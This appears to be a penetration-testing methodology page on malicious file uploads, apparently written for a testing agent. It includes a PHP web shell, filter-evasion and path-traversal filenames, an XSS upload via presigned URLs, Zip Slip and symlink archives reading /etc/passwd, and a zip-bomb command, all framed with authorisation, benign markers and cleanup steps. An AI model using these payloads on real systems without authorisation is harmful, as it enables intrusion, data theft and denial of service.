# Malicious File Upload

## Upload of Unexpected File Types (WSTG-BUSL-08)

Objective: confirm the app enforces its own stated file-type allow-list, checked properly rather than superficially.

Checklist: is validation client-side JS only (bypassed via proxy)? `Content-Type` header only (spoofable)? File extension only? Are uploaded files, even rejected-type ones that landed somewhere, reachable by a guessable URL? Can a file smuggle executable code regardless of declared type? Is the upload destination path validated (e.g. a ZIP with an internal traversal path extracting outside the upload directory; Zip Slip below)?

## Upload of Malicious Files (WSTG-BUSL-09)

Objective: even an *accepted* file type can carry malicious content.

### Web Shells

If uploaded content lands in the webroot and the server executes that file type, a web shell yields RCE:
```php
<?php
    if ($_SERVER['REMOTE_HOST'] === "FIXME") { // restrict to your own testing IP
        if(isset($_REQUEST['cmd'])){
            $cmd = ($_REQUEST['cmd']);
            echo "<pre>\n"; system($cmd); echo "</pre>";
        }
    }
?>
```
```
https://example.org/7sna8uuorvcx3x4fx.php?cmd=cat+/etc/passwd
```
Protect the shell during testing (random filename, password gate, IP restriction) and **always remove it when done**.

A web shell that executes on a host in scope → `skill_ref('internal-methodology', 'c2-shells')` to hold a real shell, then `skill_ref('linux-host-methodology', 'linux-privesc')` or `skill_ref('windows-host-methodology', 'windows-privesc')` for the OS found.

### Filter Evasion

Determine whether filtering is client-side (proxy bypass) or server-side, then try:
```
Content-Type spoofing:      set Content-Type: image/jpeg regardless of actual content
Uncommon extensions:        file.php5, file.shtml, file.asa, file.jsp, file.phtml, file.cshtml
Double extensions:          file.jpg.php, file.png.php  (depends on server extension-match logic)
File signature/magic bytes: prepend a valid image header before the payload
Case variation:             file.PhP, file.AspX
Multiple filenames in one request: submit different values per field if the request has several
Trailing characters:        file.asp... , file.php;jpg , file.asp%00.jpg , 1.jpg%00.php
Nginx path confusion (misconfigured): test.jpg/x.php executed as x.php
.htaccess abuse (Apache):   AddType application/x-httpd-php .png  → .png files now execute as PHP
```
A check that decodes the image passes a real picture with the code in its metadata, saved under a script extension:
`exiftool -all= -Comment='<?php echo 6*7; ?>' in.jpg -o out.php` (`-all=` first: a leftover XMP `<?xpacket` breaks PHP
where `short_open_tag` is on). `42` among the image bytes is the proof; the code served as text means no handler ran it,
and a comment gone from the stored file means the server re-encodes.

Real filters often need several techniques combined.

### IIS / Windows: traversal write into the webroot (upload-to-execution chain)

When an upload or "save as" feature builds its destination from a client-supplied filename or path, a traversal turns an upload into a **write to an arbitrary directory the application identity can modify**. On IIS the usual target is the web root, where a script extension runs as the application. Live component abuse once ASP executes (`Server.CreateObject`, ProgIDs) is a separate test: `skill_ref('web-injection-other', 'classic-asp-com')`; reading ASP source: `skill_ref('code-audit-languages', 'classic-asp-vbscript')`. Traversal encodings and Windows path quirks: `skill_ref('web-authz', 'path-traversal')`.

**Prerequisites.** IIS (`Server: Microsoft-IIS/x`, `X-Powered-By: ASP.NET`, `.asp`/`.aspx`/`.ashx` URLs); a filename, path, folder or `ZIP` entry parameter you control; the operator's approval, because every step writes to the target (`state-change`, and a writable webroot is the point of the finding, so register each file as a fixture first with the exact path and how it is removed, `rules/core.md` §2).

**Ordered procedure** (stop at the first grade that proves the finding):
1. **Find the traversal with a benign extension.** Submit a filename containing `..\` and `../` (Windows accepts both), `..%5c`, `..%2f`, `%2e%2e%5c`, and a rooted form (`\x.txt`, `C:\…` only if the app takes a full path). Walk one level up per attempt. Success = a harmless marker file `up-<random>.txt` (content `<random>`) that is later retrievable *outside* the upload folder; confirm by fetching it by URL at the level you wrote to, or by an app listing. This step already proves arbitrary file write; most reports should stop here if script handlers are out of scope.
2. **Locate the web root.** From errors and traces (`Server.MapPath`, `C:\inetpub\wwwroot\<site>`, physical paths in `web.config`/`applicationHost.config` leaks), headers, or by observing at which depth your marker becomes URL-addressable. Default site root is `C:\inetpub\wwwroot`, but the application directory is what matters.
3. **Check that a handler would run the file, without running anything harmful.** Write **one** file whose only effect is arithmetic: classic ASP `<%= 6*7 %>` as `up-<random>.asp`, ASP.NET `<%@ Page Language="C#" %><%= 6 * 7 %>` as `up-<random>.aspx`. Request it: a body of `42` proves server-side execution on that path. Do not include process execution, file reads, `CreateObject`, or a web shell. Which extensions execute depends on the installed IIS features and the handler list (ASP Classic and ASP.NET are optional roles): older IIS versions also script-mapped `.asa`, `.cer` and `.cdx` to the ASP engine; check this host's handler mappings (observe the response, or `appcmd list config -section:system.webServer/handlers` if you have access) rather than assuming.
4. **If an extension denylist blocks step 3**, vary the name one technique at a time (these exploit differences between the filter's view of the name and what Windows stores): alternate script extensions (`.cer`, `.asa`, `.ashx`, `.asmx`, `.svc`), case (`.AsP`), trailing dot or space (`x.asp.`, `x.asp `: the file system strips them), NTFS alternate data stream suffix (`x.asp::$DATA`), 8.3 short names, and a double extension. Also test that an `Content-Type`-only or client-side check is not the only filter.
5. **Do not touch `web.config`.** A `web.config` written into a directory can remap handlers so any extension executes; overwriting an existing one breaks the application (`destructive`) and creating one changes handler behaviour for a folder. Report it as an impact of the proven write primitive without testing it, unless the operator explicitly approves a controlled test in a throwaway directory.
6. **Permissions evidence.** Write success tells you the app-pool identity has modify rights on the target directory; record the directory and which of the following exists: the upload folder is under the webroot, scripts are executable there (handler `accessPolicy` includes `Script`), and `requestFiltering` `fileExtensions` allows the extension.

**Negative controls.** The same filename without traversal lands in the upload folder; a plain `.txt` outside the app is not served (write succeeded elsewhere: still a finding, with different impact); a `.asp` marker returned as text means the folder has no script handler.

**Cleanup and completion.** Remove every file you created: through the application's own delete/replace function if it honors the same path, or hand the owner the exact list of paths. A script-extension file left in the webroot is a standing risk: prefer proving execution once and replacing the content with the benign `.txt` marker only if the owner cannot remove it immediately, and record anything left. Done when: traversal result (benign write) recorded with its control, web root and depth recorded, handler check recorded (executed / not executed / not tested with reason), and cleanup confirmed. Remediation to cite: derive destination from a server-generated name, canonicalize and verify the resolved path stays inside the upload directory, store uploads outside the webroot or in a directory with `accessPolicy="Read"` and no script handlers, allowlist extensions, and run the app pool identity with the minimum write rights.

### Presigned upload URLs

When the app gives the client a signed URL to upload directly to object storage, the signature often pins only the path or object key while headers remain free. Request a signed URL for a benign file, then upload different bytes and headers to that URL.

```bash
curl -s "https://<TARGET>/api/sign?filename=ok.png&contentType=image/png" -H "Authorization: Bearer $TOKEN" -o sign.json
SIGNED_URL=$(jq -r '.url' sign.json)
curl -s -X PUT "$SIGNED_URL" -H "Content-Type: text/html" -H "Content-Disposition: inline; filename=evil.html" \
  --data-binary '<html><script>alert(document.domain)</script></html>'
curl -sI "<served-url>"; curl -s "<served-url>" | head -5
```

Test: override `Content-Type` (`text/html`, `image/svg+xml`, `application/x-msdownload`), set `Content-Disposition: inline`, ask the signing endpoint for a public ACL (`acl=public-read`, `x-amz-acl`) and look for it in the signed query or headers, bend the `key` in the signing request to escape a tenant prefix (`user-123/avatar.png` → `../admin/welcome.html`), and replay a stale signed URL to overwrite the same key after the legitimate upload. For an S3 POST policy, decode the policy (`base64 -d`) and look for `Content-Type` absent from the conditions, a missing `starts-with` lock on `key`, or no `eq` on ACL. An `x-amz-*` header added at upload counts only when `X-Amz-SignedHeaders` names it: S3 answers `AccessDenied` with `HeadersNotSigned`. On another S3-compatible store, test whether an unsigned `x-amz-acl: public-read` is accepted. The proof is the served file being rendered as HTML/JS, readable without a signature because of the ACL you chose, or written outside the intended prefix; upload only owned marker content.

### Resumable and chunked uploads: swap at finalize

For tus, S3 multipart and Google-style resumable uploads the auth check often runs at init while the bytes and metadata arrive later. Initialize with `image/png`, stream bytes carrying a harmless marker (never a live shell on an engagement without approval), then complete or finalize with forged metadata naming another filename and `Content-Type`/`Content-Disposition`. Mirror it on S3 multipart: initiate with a safe content type and complete with parts whose served type is what finalize declares. A stored object served as `text/html` or under a script extension, with no execution needed, proves the bypass; pair with `nosniff`/`Content-Disposition` checks below.

### Access-before-scan race

Pipelines that accept the upload, mark it pending, then run AV/CDR asynchronously leave a window where the file is fetchable before scanning. After upload, fetch the returned URL repeatedly in parallel for a short bounded burst (not a flood) and compare the first responses to the settled state. An EICAR test file accepted and still fetchable serves as a scanning-gap test; an EICAR untouched after acceptance is a finding on its own. Stay within the rate the engagement allows and record the timing.

### Header-driven render abuse

When the bytes cannot reach execution, the served response headers can still turn an upload into active content: a reflected `Content-Type: text/html`, `Content-Disposition: inline`, missing `X-Content-Type-Options: nosniff`, a wildcard `Access-Control-Allow-Origin` on the served response (a JSON/JS file becomes a cross-origin script source), or cache keys that omit `Vary` on content type. Upload an HTML file under the accepted extension and read the served headers; a rendered `<script>` in your own upload is the proof. Chain with `web-xss` only where another origin/user reads the file.

### Filename and path tricks

When storage trusts the original multipart filename, test path separators (`../../../../var/www/html/name`, Windows backslash variants, absolute paths, `....//....//`), trailing dots/spaces, URL-encoded separators (`..%2fx.php`, `%2e%2e%2f`: for a server that strips a literal `../` and decodes the name afterwards; one directory up may run scripts where the upload folder does not), `CON`/`NUL` reserved names on Windows, `shell.php:.png` and `shell.php::$DATA` (NTFS ADS), and a trailing slash. After each accepted variant, fetch the returned URL and any predictable storage path to see where the file actually landed. The IIS webroot traversal chain is above; a generic write outside the upload directory is already a finding (state the destination).

### Exhaustion before declaring hardened

Before calling an upload boundary hardened, run the families above across every transport the target exposes (REST multipart, GraphQL `Upload`, tus/resumable, presigned PUT/POST, raw PUT) and document each rejected variant with request shape, response and exact rejection reason. Name the families tried and their rejections in the finding; a WAF block at the edge is an obstacle to vary around, not proof the origin rejects it.

### Malicious File Contents

**Malware scanning bypass**: upload the EICAR test string (flagged by every AV engine) and confirm the app quarantines/rejects it. For document-based apps, also test malicious Office macros (Metasploit/SET).

**Zip Slip / archive directory traversal** — if the app extracts uploaded archives, an internal path like `../../../../tmp/traversed` writes outside the extraction directory:
```bash
mkdir -p a/b/c
echo 'base' > a/b/c/base
echo 'traversed' > traversed
cd a/b/c
zip test.zip base ../../../traversed
unzip -l test.zip   # verify contents before uploading
```
Gray-box vulnerable pattern (Java), no path validation on the entry name:
```java
File f = new File(destinationDir, e.getName());   // e.getName() unsanitized
```

**Archive symlink attacks** — distinct from Zip Slip, no `../` needed:
```bash
ln -s /etc/passwd link.txt
tar -czf malicious.tar.gz link.txt
# upload, then check: is the symlink extracted as-is? does the app
# follow it when later reading "link.txt"? does that leak /etc/passwd?
```

**Zip bombs** — decompression-ratio DoS (gzip equally affected):
```bash
dd if=/dev/zero bs=1M count=1024 | zip -9 > bomb.zip   # 1GB of zeros -> ~1MB zip bomb
```
⚠️ **Only with written approval**: a successful zip bomb is a genuine DoS and on auto-scaling cloud infrastructure costs the client money.

**Format-specific concerns per allowed type**: XML → XXE and billion-laughs (`web-injection-xml`); images → max pixel/frame dimensions; CSV → formula injection (`web-injection-other`); Office → macros; PDF → embedded JavaScript.

Gray-box grep targets: Java `new file`/`import`/`upload`/`getFileName`;
C/C++ `open`/`fopen`; PHP `move_uploaded_file()`/`file_put_contents()`/
`parse_ini_file()`/`copy()`/`include()`/`require()`.

Once the upload is accepted and a server-side converter (ImageMagick, Ghostscript, ExifTool, LibreOffice, ffmpeg, LaTeX, wkhtmltopdf/Chrome/WeasyPrint) processes it: fingerprint the engine and test file read/SSRF classes → `skill_ref('web-injection-other', 'document-media-fingerprint-image')` (fingerprint first) then `document-media-exiftool-office-pdf`. An office file converted by LibreOffice: `skill_ref('web-injection-other', 'document-media-exiftool-office-pdf')` § A spreadsheet that loads its data source on conversion.
